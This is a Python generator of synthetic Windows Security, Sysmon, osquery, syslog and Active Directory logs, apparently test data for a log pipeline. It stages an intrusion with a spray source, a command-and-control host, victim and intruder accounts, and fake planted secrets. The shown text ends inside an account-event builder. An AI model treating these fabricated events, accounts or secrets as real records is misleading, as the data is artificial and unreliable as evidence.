#!/usr/bin/env python3
"""Synthetic endpoint security sources: Windows Security, Sysmon, osquery, syslog, Active Directory.

    generate.py --out DIR [--rows N] [--seed S] [--people P] [--days D]

Deterministic, standard library only. Format of the output: ../../CONTRACTS.md section 4.
A fixed part holds every event kind, the personas, one incident and the planted secrets; its counts do
not depend on N. N background events are added around it, and never involve a persona or the incident.

With --people or --days (demo and load test) the background comes from P more people over D days, with
busy and quiet users, servers and hours, and is written in slices of time: memory does not grow with N.
Then `sensitive` in planted.json covers the fixed people and a sample of the others.

Windows records have the shape windowseventlogreceiver emits with `raw: false` and `resolve_sids`
enabled (contrib/pkg/stanza/operator/input/windows/xml.go, security.go and the receiver's
sid_enrichment_windows.go). For the Security channel that means: `message` is the first line only,
`details` is the parsed message, and the full text is in `rendering_info.message`.
"""
import argparse
import base64
import bisect
import datetime as dt
import hashlib
import itertools
import json
import os
import random
import re
import uuid

UTC = dt.timezone.utc
START = dt.datetime(2026, 12, 14, 8, 0, tzinfo=UTC)
SPAN = 60 * 3600  # seconds of background
DOMAIN_SID = "S-1-5-21-2718903415-3950112467-1482267310"
OLD_DOMAIN_SID = "S-1-5-21-1908446722-2836017395-3127750468"  # migrated-from domain, for SID history
MAIL, FQDN, BASE_DN = "example.com", "corp.example.com", "DC=corp,DC=example,DC=com"

# logon, full name, RID, Linux uid, department, title, manager logon, workstation, address
PEOPLE = [
    ("alice.johnson", "Alice Johnson", 1104, 20104, "Engineering", "Staff Engineer", "henry.osei", "WS-0142", "10.20.4.142"),
    ("david.chen", "David Chen", 1105, 20105, "Finance", "Financial Analyst", "irene.novak", "WS-0143", "10.20.4.143"),
    ("priya.raman", "Priya Raman", 1106, 20106, "Legal", "Counsel", "irene.novak", "WS-0144", "10.20.4.144"),
    ("maria.lopez", "Maria Lopez", 1107, 20107, "Marketing", "Campaign Manager", "irene.novak", "WS-0145", "10.20.4.145"),
    ("bob.smith", "Bob Smith", 1108, 20108, "Engineering", "Software Engineer", "henry.osei", "WS-0146", "10.20.4.146"),
    ("carol.white", "Carol White", 1109, 20109, "IT Operations", "Systems Administrator", "henry.osei", "WS-0147", "10.20.4.147"),
    ("frank.miller", "Frank Miller", 1110, 20110, "Engineering", "Data Engineer", "henry.osei", "WS-0148", "10.20.4.148"),
    ("grace.kim", "Grace Kim", 1111, 20111, "Sales", "Account Executive", "irene.novak", "WS-0149", "10.20.4.149"),
    ("henry.osei", "Henry Osei", 1112, 20112, "Engineering", "VP Engineering", "irene.novak", "WS-0150", "10.20.4.150"),
    ("irene.novak", "Irene Novak", 1113, 20113, "Executive", "Chief Operating Officer", None, "WS-0151", "10.20.4.151"),
    ("karen.silva", "Karen Silva", 1114, 20114, "Support", "Support Lead", "irene.novak", "WS-0152", "10.20.4.152"),
    ("liam.murphy", "Liam Murphy", 1115, 20115, "Engineering", "Site Reliability Engineer", "henry.osei", "WS-0153", "10.20.4.153"),
    ("adm.jwalker", "James Walker", 1120, 20120, "IT Operations", "Domain Administrator", "henry.osei", "WS-0160", "10.20.4.160"),
    ("svc.sqlbackup", "SQL Backup Service", 1130, 20130, "IT Operations", "Service account", "carol.white", "SRV-SQL01", "10.20.1.31"),
    ("svc.deploy", "Deployment Service", 1131, 20131, "Engineering", "Service account", "liam.murphy", "SRV-APP01", "10.20.1.32"),
]
NEW_HIRES = [("nina.patel", "Nina Patel", 1201, 20201), ("oscar.lindqvist", "Oscar Lindqvist", 1202, 20202),
             ("paula.fischer", "Paula Fischer", 1203, 20203), ("quentin.dubois", "Quentin Dubois", 1204, 20204)]
# A local account: its SID and its "domain" are those of one machine.
LOCAL_USER, LOCAL_HOST, LOCAL_SID = "kiosk.ops", "SRV-RDP01", "S-1-5-21-3311902754-1190238845-1650073392"
COMPUTER_SIDS = {"WS-0147": DOMAIN_SID + "-3003"}
RENAMED_FROM = ("maria.garcia", "Maria Garcia")
RENAMED_AT = dt.datetime(2026, 12, 15, 9, 30, tzinfo=UTC)
NEAR_MISSES = ["1.2.3.4", "10.0.22621.3085", "1.3.6.1.4.1.311.2.1.12", "14.12.2026", "09:12:33", "v10.2.0.1", "FileVersion: 10.2.0.1", "FileVersion: 7.2.1.0",
               "[Convert]::FromBase64String", "[Ops]::Add(1)", "Microsoft.NET", "v4.0.30319", "0000:03:00.0", "version 3.1.4.1", "std::chrono::seconds",
               "127.0.0.1", "0.0.0.0", "8.2102.0", "22.04.5 LTS", "15.7.2"]
# ---- the incident (Gen.incident). These accounts, machines and addresses occur nowhere else.
VICTIM = ("tara.nguyen", "Tara Nguyen", 1140, 20140, "IT Operations", "Help Desk Analyst", "henry.osei", "WS-0177", "10.20.4.177")
INTRUDER = ("support.sync", "Support Sync", 1301, 20301, "IT Operations", "Support", None, "SRV-MGMT01", "10.20.1.41")
SPRAY_IP, C2_IP, C2_HOST = "192.0.2.66", "192.0.2.140", "cdn-sync.example.net"
GATEWAY, TARGET = ("SRV-GW01", "10.20.1.40"), ("SRV-MGMT01", "10.20.1.41")
GUESSED = [f"{a}.{b}" for a in ("anna", "brian", "claire", "derek") for b in ("adams", "baker", "carter", "dixon", "ellis", "foster", "grant", "hughes")]
# ---- the population of --people
FIRST = """Aaron Abigail Adrian Agnes Amir Amelia Andre Anita Arjun Astrid Beatriz Benjamin Bianca Bruno Camila Cedric Chloe Conrad Dahlia Damian Delia Diego
Edith Elias Elena Emil Esther Fabian Farah Felix Fiona Gabriel Gemma Gideon Greta Hannah Hassan Hector Hilda Hugo Ibrahim Imogen Ines Isaac Ivana Jasper
Jelena Joanna Jonas Julia Kamal Katya Kenji Kira Lars Leila Leon Lucia Magnus Malik Marcus Miriam Mona Naomi Nadia Nils Noor Olga Omar Oskar Petra Rafael
Ravi Rosa Ruben Sabine Samir Selma Simon Sofia Stefan Sunita Tariq Tessa Theo Tobias Ursula Valerie Viktor Wanda Yara Yusuf""".split()
LAST = """Abbott Acosta Ahmed Almeida Andersen Aziz Barros Bauer Becker Bennett Bergman Bianchi Bishara Blum Bosch Brandt Calloway Cardoso Castellan Chandra Cohen
Costa Dalton Delgado Demir Drummond Duarte Eriksen Farouk Fernandes Ferrari Fontaine Fraser Gallagher Garrido Gupta Haddad Hakimi Halvorsen Hartmann Hoffman
Horvath Ibarra Ivanov Jansen Jimenez Kaminski Kapoor Keller Khan Kowalski Kruger Larsen Lefevre Lindgren Lombardi Maddox Marchetti Matsuda Mehta Mendoza Moreau
Nakamura Navarro Nielsen Okafor Olsen Ortega Pacheco Petrov Pereira Quigley Ramires Rasmussen Reuter Ricci Rosenthal Saito Salazar Sandoval Schmidt Shapiro
Sorensen Suzuki Tanaka Thornton Vasquez Villanueva Vogel Wagner Weiss Whitaker Yamamoto Zeller Zhang Zimmerman""".split()
SERVICES = "billing backup reporting monitor scanner etl search queue mailer print archive invoice sync inventory patch".split()
JOBS = [("Engineering", ("Software Engineer", "Data Engineer", "Quality Engineer")), ("Sales", ("Account Executive", "Sales Engineer")), ("Finance", ("Financial Analyst", "Accountant")),
        ("Support", ("Support Specialist",)), ("Marketing", ("Content Manager", "Designer")), ("IT Operations", ("Systems Administrator", "Help Desk Analyst")),
        ("Human Resources", ("Recruiter", "HR Partner")), ("Legal", ("Counsel",))]
MAX_PEOPLE, SAMPLE, SLICE = 8000, 100, dt.timedelta(minutes=15)
END = dt.datetime(2026, 12, 17, tzinfo=UTC)  # of --days; the fixed part lies in the last three days
PERSONAS = {"alice.johnson", "david.chen", "priya.raman", "maria.lopez"}
GROUPS = {  # name -> (SID, domain, resolver type)
    "Administrators": ("S-1-5-32-544", "Builtin", "Alias"),
    "Remote Desktop Users": ("S-1-5-32-555", "Builtin", "Alias"),
    "Kiosk Users": (LOCAL_SID + "-1005", LOCAL_HOST, "Alias"),
    "GRP-VPN-Users": (DOMAIN_SID + "-2107", "CORP", "Alias"),
    "GRP-Finance-RW": (DOMAIN_SID + "-2108", "CORP", "Alias"),
}
SERVERS = {"SRV-DC01": "10.20.1.10", "SRV-FILE01": "10.20.1.20", "SRV-RDP01": "10.20.1.21", "SRV-SQL01": "10.20.1.31"}
AUDIT = ("Microsoft-Windows-Security-Auditing", "{54849625-5478-4994-a5ba-3e3b0328c30d}")
SYSMON = ("Microsoft-Windows-Sysmon", "{5770385f-c22a-43e0-bf4c-06f5698ffbd9}")

# image, original name, description, product, company, version, parent image
SYS32 = "C:\\Windows\\System32\\"
IMAGES = {
    "powershell": (SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", "PowerShell.EXE", "Windows PowerShell",
                   "Microsoft® Windows® Operating System", "Microsoft Corporation", "10.0.22621.3085 (WinBuild.160101.0800)"),
    "cmd": (SYS32 + "cmd.exe", "Cmd.Exe", "Windows Command Processor",
            "Microsoft® Windows® Operating System", "Microsoft Corporation", "10.0.22621.3085 (WinBuild.160101.0800)"),
    "net": (SYS32 + "net.exe", "net.exe", "Net Command",
            "Microsoft® Windows® Operating System", "Microsoft Corporation", "10.0.22621.1 (WinBuild.160101.0800)"),
    "curl": (SYS32 + "curl.exe", "curl.exe", "The curl executable",
             "The curl executable", "curl, https://curl.se/", "8.4.0"),
    "teams": ("C:\\Users\\{user}\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe", "Teams.exe", "Microsoft Teams",
              "Microsoft Teams", "Microsoft Corporation", "1.6.00.35961"),
    "outlook": ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "Outlook.exe", "Microsoft Outlook",
                "Microsoft Outlook", "Microsoft Corporation", "16.0.17126.20132"),
    "sqlbackup": ("C:\\Program Files\\Backup\\sqlbackup.exe", "sqlbackup.exe", "SQL Backup Agent",
                  "Backup Agent", "Example Software", "7.2.1.0"),
    "svchost": (SYS32 + "svchost.exe", "svchost.exe", "Host Process for Windows Services",
                "Microsoft® Windows® Operating System", "Microsoft Corporation", "10.0.22621.1 (WinBuild.160101.0800)"),
}
MESSAGES = {"%%1832": "Identification", "%%1833": "Impersonation", "%%1840": "Delegation", "%%1842": "Yes", "%%1843": "No",
            "%%2313": "Unknown user name or bad password.", "%%2307": "Account locked out.", "%%2310": "Account currently disabled.",
            "%%1936": "%%1936", "%%1937": "%%1937", "%%1938": "%%1938", "%%1793": "<value not set>", "%%1794": "<never>",
            "%%1797": "All", "%%2080": "Account Disabled", "%%2082": "'Password Not Required' - Enabled",
            "%%2084": "'Normal Account' - Enabled"}


def text(v):
    """Event parameter -> how the message shows it."""
    return "\n".join(MESSAGES.get(p.strip(), p.strip() if i else p) for i, p in enumerate(v.split("\r\n")))


# ------------------------------------------------ port of security.go: message -> details

def parse_security(message):
    lines = []
    for ln in message.strip().split("\n"):
        depth = len(ln) - len(ln.lstrip("\t"))
        s = ln.strip()
        if not s:
            lines.append(("empty", depth, "", ""))
        elif ":\t" in s:
            k, v = s.split(":\t", 1)
            lines.append(("pair", depth, k.strip(), v.strip()))
        elif s.endswith(":"):
            lines.append(("key", depth, s[:-1], ""))
        else:
            lines.append(("value", depth, "", s))
    pos = 1
    kind, _, k, v = lines[0]
    if kind in ("pair", "empty"):
        return message, {}
    subject, details, more = v or k, {}, []

    def indented(depth):
        return pos < len(lines) and lines[pos][0] != "empty" and lines[pos][1] >= depth

    def sublist(depth):
        nonlocal pos
        out = []
        while indented(depth):
            t, _, k, v = lines[pos]
            pos += 1
            if t in ("value", "key"):
                out.append(v or k)
        return out

    while pos < len(lines):
        kind, depth, k, v = lines[pos]
        pos += 1
        if kind == "value":
            more.append(v)
        elif kind == "pair":
            details[k] = [v] + sublist(depth + 1) if indented(depth + 1) else v
        elif kind == "key":
            if not indented(depth + 1):
                details[k] = "-"
                continue
            sub = {}
            while pos < len(lines):
                t, _, k2, v2 = lines[pos]
                pos += 1
                if t == "empty":
                    break
                if t == "pair":
                    sub[k2] = v2
                elif t == "key":
                    sub[k2] = sublist(depth + 2) if indented(depth + 2) else "-"
            details[k] = sub
    if more:
        details["Additional Context"] = more
    return subject, details


def line(rec):
    return json.dumps(rec, ensure_ascii=False, separators=(",", ":"))


class Output:
    """The source files. Each write() appends the events in the buffers, in order of time, and empties them."""
    NAMES = ("windows_security.jsonl", "windows_sysmon.jsonl", "osquery_results.log", "syslog.log", "active_directory.jsonl")

    def __init__(self, folder):
        os.makedirs(folder, exist_ok=True)
        self.files = [open(os.path.join(folder, n), "w", encoding="utf-8", newline="\n") for n in self.NAMES]
        self.next = ({}, {})

    def __enter__(self):
        return self

    def __exit__(self, *_):
        for f in self.files:
            f.close()

    def write(self, g):
        lines = []
        for i, (f, rows) in enumerate(zip(self.files, (g.win, g.sysmon, g.osq, g.syslog, g.ad))):
            rows.sort(key=lambda x: x[0])
            if i < 2:  # record IDs rise per computer and channel
                nxt = self.next[i]
                for _, b in rows:
                    nxt[b["computer"]] = b["record_id"] = nxt.get(b["computer"], 1_298_000 + 10_000 * len(nxt)) + 1
            new = [rec if isinstance(rec, str) else line(rec) for _, rec in rows]
            f.writelines(x + "\n" for x in new)
            lines += new
            rows.clear()
        return lines


class Gen:
    def __init__(self, seed):
        self.r = random.Random(seed)
        self.win, self.sysmon, self.osq, self.syslog, self.ad = [], [], [], [], []
        self.counts, self.secrets, self.device_ids = {}, [], set()
        self.sid_names = {"S-1-0-0": ("", "NULL SID", "WellKnownGroup"), "S-1-5-7": ("NT AUTHORITY", "ANONYMOUS LOGON", "WellKnownGroup"),
                          "S-1-5-18": ("NT AUTHORITY", "SYSTEM", "WellKnownGroup"), "S-1-5-19": ("NT AUTHORITY", "LOCAL SERVICE", "WellKnownGroup"),
                          "S-1-5-20": ("NT AUTHORITY", "NETWORK SERVICE", "WellKnownGroup"),
                          "S-1-5-90-0-1": ("Window Manager", "DWM-1", "User"), "S-1-5-96-0-0": ("Font Driver Host", "UMFD-0", "User")}
        for name, (sid, dom, kind) in GROUPS.items():
            self.sid_names[sid] = ("BUILTIN" if dom == "Builtin" else dom, name, kind)
        self.people = {}
        for p in PEOPLE:
            self.add_person(*p)
        for p in NEW_HIRES:
            self.add_person(*p, "Engineering", "Software Engineer", "henry.osei", "WS-0170", "10.20.4.170")
        self.add_person(LOCAL_USER, "Kiosk Operator", 1001, 1001, "IT Operations", "Local account", None, LOCAL_HOST, "10.20.1.21", LOCAL_HOST, LOCAL_SID)
        self.add_person(*VICTIM)
        self.add_person(*INTRUDER)
        self.linux = dict(self.LINUX)
        self.windows_clients = {VICTIM[7]: VICTIM[8]}
        for host, sid in COMPUTER_SIDS.items():
            self.sid_names[sid] = ("CORP", host + "$", "Computer")
        # Priya's SID cannot be resolved on the server that logs it: only user_directory knows it.
        del self.sid_names[self.people["priya.raman"]["sid"]]
        self.hashes = {k: [hashlib.new(h, ("img:" + k).encode()).hexdigest() for h in ("sha1", "md5", "sha256")]
                       for k in list(IMAGES) + ["bash", "curl-linux", "useradd", "mysqldump", "git", "zoom", "psql", "ssh"]}
        self.background = [n for n in self.people if n not in PERSONAS and "." in n and not n.startswith(("svc.", "adm."))
                           and n not in {h[0] for h in NEW_HIRES} | {LOCAL_USER, VICTIM[0], INTRUDER[0]}]

    def add_person(self, logon, full, rid, uid, dept, title, manager, host, ip, domain="CORP", prefix=DOMAIN_SID):
        self.people[logon] = dict(logon=logon, full=full, domain=domain, sid=f"{prefix}-{rid}", uid=uid, dept=dept, title=title, manager=manager,
                                  host=host, ip=ip, mail=f"{logon}@{MAIL}", upn=f"{logon}@{FQDN}", mac=f"mac-{uid % 1000:04d}")
        self.sid_names[f"{prefix}-{rid}"] = (domain, logon, "User")

    # ---- helpers
    def hexid(self, lo=0x40000, hi=0x7FFFFFF):
        return hex(self.r.randint(lo, hi))

    def guid(self):
        return "{" + str(uuid.UUID(int=self.r.getrandbits(128), version=4)) + "}"

    @staticmethod
    def machine_prefix(host):
        return hashlib.sha256(("machine:" + host).encode()).hexdigest()[:8]

    def sysmon_guid(self, host):
        """Sysmon process and logon GUIDs start with four bytes of the machine's GUID."""
        g = self.guid()
        self.device_ids.add("{" + self.machine_prefix(host) + "-")
        return "{" + self.machine_prefix(host) + g[9:]

    def when(self):
        return START + dt.timedelta(microseconds=self.r.randrange(SPAN * 1_000_000))

    def secret(self, n=20):
        s = "Zq" + "".join(self.r.choice("abcdefghjkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789") for _ in range(n))
        self.secrets.append(s)
        return s

    def count(self, table, source):
        t = self.counts.setdefault(table, {})
        t[source] = t.get(source, 0) + 1

    def dn(self, full, logon=""):
        ou = "Service Accounts" if logon.startswith("svc.") else "Admins" if logon.startswith("adm.") else "Staff"
        return f"CN={full},OU={ou},OU=Accounts,{BASE_DN}"

    # ---- Windows
    def resolve(self, d):
        out = dict(d)
        for k, v in d.items():
            if k.endswith("Sid") and v in self.sid_names:
                dom, name, kind = self.sid_names[v]
                out.update({k + "_Resolved": f"{dom}\\{name}" if dom else name, k + "_Domain": dom, k + "_Account": name, k + "_Type": kind})
        return out

    def windows(self, table, t, host, eid, version, task, data, message, ok=True, user_data=None, provider=AUDIT, pub=None):
        message = message.replace("\n", "\r\n")
        first, details = parse_security(message)
        kw = ["Audit Success" if ok else "Audit Failure"]
        body = {
            "event_id": {"qualifiers": 0, "id": eid},
            "provider": {"name": provider[0], "guid": provider[1], "event_source": ""},
            "system_time": t.strftime("%Y-%m-%dT%H:%M:%S.%f") + f"{self.r.randrange(10)}Z",
            "computer": f"{host}.{FQDN}", "channel": "Security", "record_id": 0, "level": "Information",
            "message": first, "task": task, "opcode": "Info", "keywords": kw, "event_data": self.resolve(data), "version": version,
            "execution": {"process_id": 808 if eid != 4688 else 4, "thread_id": self.r.randrange(200, 9000, 4)},
            "correlation": {"activity_id": self.guid()} if eid in (4624, 4625, 4648, 4720) else {},
            "rendering_info": {"culture": "en-US", "message": message, "level": "Information", "task": task, "opcode": "Info",
                               "channel": "Security", "provider": pub or "Microsoft Windows security auditing.", "keywords": kw},
        }
        if details:
            body["details"] = details
        if user_data:
            body["user_data"] = user_data
        self.win.append((t, body))
        self.count(table, "windows_security")

    def subject(self, who, prefix="Subject"):
        """who: a logon name, or None for the machine itself (SYSTEM)."""
        if who is None:
            return {f"{prefix}UserSid": "S-1-5-18", f"{prefix}UserName": self.host + "$", f"{prefix}DomainName": "CORP", f"{prefix}LogonId": "0x3e7"}
        return {f"{prefix}UserSid": self.people[who]["sid"], f"{prefix}UserName": who, f"{prefix}DomainName": self.people[who]["domain"], f"{prefix}LogonId": self.hexid()}

    @staticmethod
    def subject_text(d):
        return (f"Subject:\n\tSecurity ID:\t\t{d['SubjectUserSid']}\n\tAccount Name:\t\t{d['SubjectUserName']}\n"
                f"\tAccount Domain:\t\t{d['SubjectDomainName']}\n\tLogon ID:\t\t{d['SubjectLogonId'].upper().replace('0X', '0x')}\n")

    def logon(self, t, host, who, ltype=3, ip="-", ws="-", name=None, domain="CORP", package="Kerberos", version=2, **over):
        """4624. who: logon name, or a (sid, name, domain) tuple for a built-in account."""
        self.host = host
        sid, uname, udom = who if isinstance(who, tuple) else (self.people[who]["sid"], name or who, self.people[who]["domain"] if domain == "CORP" else domain)
        local = ltype in (2, 5, 7, 9, 10, 11)
        d = self.subject(None) if local else {"SubjectUserSid": "S-1-0-0", "SubjectUserName": "-", "SubjectDomainName": "-", "SubjectLogonId": "0x0"}
        d.update({
            "TargetUserSid": sid, "TargetUserName": uname, "TargetDomainName": udom, "TargetLogonId": self.hexid(), "LogonType": str(ltype),
            "LogonProcessName": {2: "User32 ", 10: "User32 ", 5: "Advapi  ", 9: "seclogo"}.get(ltype, "Kerberos" if package == "Kerberos" else "NtLmSsp "),
            "AuthenticationPackageName": "Negotiate" if local else package, "WorkstationName": ws,
            "LogonGuid": self.guid() if package == "Kerberos" else "{00000000-0000-0000-0000-000000000000}", "TransmittedServices": "-",
            "LmPackageName": "NTLM V2" if package == "NTLM" else "-", "KeyLength": "128" if package == "NTLM" else "0",
            "ProcessId": hex(self.r.randrange(0x200, 0x1f00, 4)) if local else "0x0",
            "ProcessName": SYS32 + ("services.exe" if ltype == 5 else "svchost.exe") if local else "-",
            "IpAddress": ip, "IpPort": str(self.r.randint(49152, 65535)) if ip not in ("-", "127.0.0.1") else "0" if ip != "-" else "-",
            "ImpersonationLevel": "%%1840" if package == "Kerberos" and ltype == 3 else "%%1833",
            "RestrictedAdminMode": "%%1843" if ltype == 10 else "-"})
        if version >= 3:
            d["RemoteCredentialGuard"] = "%%1843" if ltype == 10 else "-"
        d.update({"TargetOutboundUserName": "-", "TargetOutboundDomainName": "-", "VirtualAccount": "%%1842" if uname.startswith(("DWM-", "UMFD-")) else "%%1843",
                  "TargetLinkedLogonId": self.hexid() if ltype in (2, 10) else "0x0", "ElevatedToken": "%%1842" if local or uname.startswith("adm.") else "%%1843"})
        d.update(over)
        g = lambda k: text(d.get(k, "-"))  # noqa: E731
        guard = f"\tRemote Credential Guard:\t{g('RemoteCredentialGuard')}\n" if version >= 3 else ""
        msg = f"""An account was successfully logged on.

{self.subject_text(d)}
Logon Information:
	Logon Type:		{ltype}
	Restricted Admin Mode:	{g('RestrictedAdminMode')}
{guard}	Virtual Account:		{g('VirtualAccount')}
	Elevated Token:		{g('ElevatedToken')}

Impersonation Level:		{g('ImpersonationLevel')}

New Logon:
	Security ID:		{sid}
	Account Name:		{uname}
	Account Domain:		{udom}
	Logon ID:		{d['TargetLogonId'].upper().replace('0X', '0x')}
	Linked Logon ID:		{d['TargetLinkedLogonId'].upper().replace('0X', '0x')}
	Network Account Name:	{g('TargetOutboundUserName')}
	Network Account Domain:	{g('TargetOutboundDomainName')}
	Logon GUID:		{d['LogonGuid']}

Process Information:
	Process ID:		{d['ProcessId']}
	Process Name:		{d['ProcessName']}

Network Information:
	Workstation Name:	{ws}
	Source Network Address:	{ip}
	Source Port:		{d['IpPort']}

Detailed Authentication Information:
	Logon Process:		{d['LogonProcessName']}
	Authentication Package:	{d['AuthenticationPackageName']}
	Transited Services:	{g('TransmittedServices')}
	Package Name (NTLM only):	{d['LmPackageName']}
	Key Length:		{d['KeyLength']}

This event is generated when a logon session is created. It is generated on the computer that was accessed.

The subject fields indicate the account on the local system which requested the logon. This is most commonly a service such as the Server service, or a local process such as Winlogon.exe or Services.exe.

The logon type field indicates the kind of logon that occurred. The most common types are 2 (interactive) and 3 (network).

The New Logon fields indicate the account for whom the new logon was created, i.e. the account that was logged on.

The network fields indicate where a remote logon request originated. Workstation name is not always available and may be left blank in some cases.

The impersonation level field indicates the extent to which a process in the logon session can impersonate.

The authentication information fields provide detailed information about this specific logon request.
	- Logon GUID is a unique identifier that can be used to correlate this event with a KDC event.
	- Transited services indicate which intermediate services have participated in this logon request.
	- Package name indicates which sub-protocol was used among the NTLM protocols.
	- Key length indicates the length of the generated session key. This will be 0 if no session key was requested."""
        self.windows("authentication", t, host, 4624, version, "Logon", d, msg)
        return d

    def logon_failed(self, t, host, name, ip, ws="-", ltype=3, sub="0xc000006a", domain="CORP"):
        self.host = host
        local = ltype != 3
        d = self.subject(None) if local else {"SubjectUserSid": "S-1-0-0", "SubjectUserName": "-", "SubjectDomainName": "-", "SubjectLogonId": "0x0"}
        reason, status = {"0xc0000234": ("%%2307", "0xc0000234"), "0xc0000072": ("%%2310", "0xc000006e")}.get(sub, ("%%2313", "0xc000006d"))
        if status == sub:
            sub = "0x0"
        d.update({
            "TargetUserSid": "S-1-0-0", "TargetUserName": name, "TargetDomainName": domain, "Status": status, "FailureReason": reason, "SubStatus": sub,
            "LogonType": str(ltype), "LogonProcessName": "User32 " if local else "NtLmSsp ", "AuthenticationPackageName": "Negotiate" if local else "NTLM",
            "WorkstationName": ws, "TransmittedServices": "-", "LmPackageName": "-", "KeyLength": "0",
            "ProcessId": hex(self.r.randrange(0x200, 0x1f00, 4)) if local else "0x0", "ProcessName": SYS32 + "svchost.exe" if local else "-",
            "IpAddress": ip, "IpPort": "0" if ip == "127.0.0.1" else str(self.r.randint(49152, 65535))})
        msg = f"""An account failed to log on.

{self.subject_text(d)}
Logon Type:			{ltype}

Account For Which Logon Failed:
	Security ID:		S-1-0-0
	Account Name:		{name}
	Account Domain:		{domain}

Failure Information:
	Failure Reason:		{text(reason)}
	Status:			{status.upper().replace('0X', '0x')}
	Sub Status:		{sub.upper().replace('0X', '0x')}

Process Information:
	Caller Process ID:	{d['ProcessId']}
	Caller Process Name:	{d['ProcessName']}

Network Information:
	Workstation Name:	{ws}
	Source Network Address:	{ip}
	Source Port:		{d['IpPort']}

Detailed Authentication Information:
	Logon Process:		{d['LogonProcessName']}
	Authentication Package:	{d['AuthenticationPackageName']}
	Transited Services:	-
	Package Name (NTLM only):	-
	Key Length:		0

This event is generated when a logon request fails. It is generated on the computer where access was attempted.

The Subject fields indicate the account on the local system which requested the logon. This is most commonly a service such as the Server service, or a local process such as Winlogon.exe or Services.exe.

The Logon Type field indicates the kind of logon that was requested. The most common types are 2 (interactive) and 3 (network).

The Process Information fields indicate which account and process on the system requested the logon.

The Network Information fields indicate where a remote logon request originated. Workstation name is not always available and may be left blank in some cases.

The authentication information fields provide detailed information about this specific logon request.
	- Transited services indicate which intermediate services have participated in this logon request.
	- Package name indicates which sub-protocol was used among the NTLM protocols.
	- Key length indicates the length of the generated session key. This will be 0 if no session key was requested."""
        self.windows("authentication", t, host, 4625, 0, "Logon", d, msg, ok=False)

    def logoff(self, t, host, who, ltype=3):
        p = self.people[who]
        d = {"TargetUserSid": p["sid"], "TargetUserName": who, "TargetDomainName": "CORP", "TargetLogonId": self.hexid(), "LogonType": str(ltype)}
        self.windows("authentication", t, host, 4634, 0, "Logoff", d, f"""An account was logged off.

Subject:
	Security ID:		{p['sid']}
	Account Name:		{who}
	Account Domain:		CORP
	Logon ID:		{d['TargetLogonId'].upper().replace('0X', '0x')}

Logon Type:			{ltype}

This event is generated when a logon session is destroyed. It may be positively correlated with a logon event using the Logon ID value. Logon IDs are only unique between reboots on the same computer.""")

    def explicit(self, t, host, who, target, server, ip="-", domain="CORP"):
        self.host = host
        d = {**self.subject(who), "LogonGuid": self.guid(), "TargetUserName": target, "TargetDomainName": domain,
             "TargetLogonGuid": self.guid(), "TargetServerName": f"{server}.{FQDN}", "TargetInfo": f"cifs/{server}.{FQDN}",
             "ProcessId": hex(self.r.randrange(0x400, 0x3f00, 4)), "ProcessName": SYS32 + "runas.exe", "IpAddress": ip,
             "IpPort": "0" if ip != "-" else "-"}
        self.windows("authentication", t, host, 4648, 0, "Logon", d, f"""A logon was attempted using explicit credentials.

{self.subject_text(d).rstrip()}
	Logon GUID:		{d['LogonGuid']}

Account Whose Credentials Were Used:
	Account Name:		{target}
	Account Domain:		{domain}
	Logon GUID:		{d['TargetLogonGuid']}

Target Server:
	Target Server Name:	{d['TargetServerName']}
	Additional Information:	{d['TargetInfo']}

Process Information:
	Process ID:		{d['ProcessId']}
	Process Name:		{d['ProcessName']}

Network Information:
	Network Address:	{ip}
	Port:			{d['IpPort']}

This event is generated when a process attempts to log on an account by explicitly specifying that account's credentials.  This most commonly occurs in batch-type configurations such as scheduled tasks, or when using the RUNAS command.""")

    def created(self, t, host, who, image, cmd, parent, target=None, elevation="%%1938", label="S-1-16-8192"):
        """4688."""
        self.host = host
        img = IMAGES[image][0].format(user=who)
        if isinstance(target, tuple):  # a service account of the machine: its SID, the name of the computer account
            tgt = {**self.subject(None, "Target"), "TargetUserSid": target[0], "TargetLogonId": target[1]}
        else:
            tgt = self.subject(target, "Target") if target else {"TargetUserSid": "S-1-0-0", "TargetUserName": "-", "TargetDomainName": "-", "TargetLogonId": "0x0"}
        d = {**self.subject(who), "NewProcessId": hex(self.r.randrange(0x400, 0x7f00, 4)), "NewProcessName": img, "TokenElevationType": elevation,
             "ProcessId": hex(self.r.randrange(0x400, 0x7f00, 4)), "CommandLine": cmd, **tgt, "ParentProcessName": parent, "MandatoryLabel": label}
        self.windows("process_activity", t, host, 4688, 2, "Process Creation", d, f"""A new process has been created.

Creator {self.subject_text(d)}
Target Subject:
	Security ID:		{d['TargetUserSid']}
	Account Name:		{d['TargetUserName']}
	Account Domain:		{d['TargetDomainName']}
	Logon ID:		{d['TargetLogonId'].upper().replace('0X', '0x')}

Process Information:
	New Process ID:		{d['NewProcessId']}
	New Process Name:	{img}
	Token Elevation Type:	{elevation}
	Mandatory Label:		{label}
	Creator Process ID:	{d['ProcessId']}
	Creator Process Name:	{parent}
	Process Command Line:	{cmd}

Token Elevation Type indicates the type of token that was assigned to the new process in accordance with User Account Control policy.

Type 1 is a full token with no privileges removed or groups disabled.  A full token is only used if User Account Control is disabled or if the user is the built-in Administrator account or a service account.

Type 2 is an elevated token with no privileges removed or groups disabled.  An elevated token is used when User Account Control is enabled and the user chooses to start the program using Run as administrator.  An elevated token is also used when an application is configured to always require administrative privilege or to always require maximum privilege, and the user is a member of the Administrators group.

Type 3 is a limited token with administrative privileges removed and administrative groups disabled.  The limited token is used when User Account Control is enabled, the application does not require administrative privilege, and the user does not choose to start the program using Run as administrator.""")

    def account(self, t, eid, who, by="adm.jwalker", host="SRV-DC01", **over):
        """4720 created, 4722 enabled, 4725 disabled, 4726 deleted, 4740 locked out."""
        self.host = host
        p = self.people[who]
        base = {"TargetUserName": who, "TargetDomainName": p["domain"], "TargetSid": p["sid"], **self.subject(by)}
        head, tail, title, task, ver = "", "", "Target Account", "User Account Management", 0
        if eid == 4720:
            uac = "%%2080\r\n\t\t%%2082\r\n\t\t%%2084"
            base.update({"PrivilegeList": "-", "SamAccountName": who, "DisplayName": p["full"], "UserPrincipalName": p["upn"],
                         "HomeDirectory": "%%1793", "HomePath": "%%1793", "ScriptPath": "%%1793", "ProfilePath": "%%1793", "UserWorkstations": "%%1793",
                         "PasswordLastSet": "%%1794", "AccountExpires": "%%1794", "PrimaryGroupId": "513", "AllowedToDelegateTo": "-",
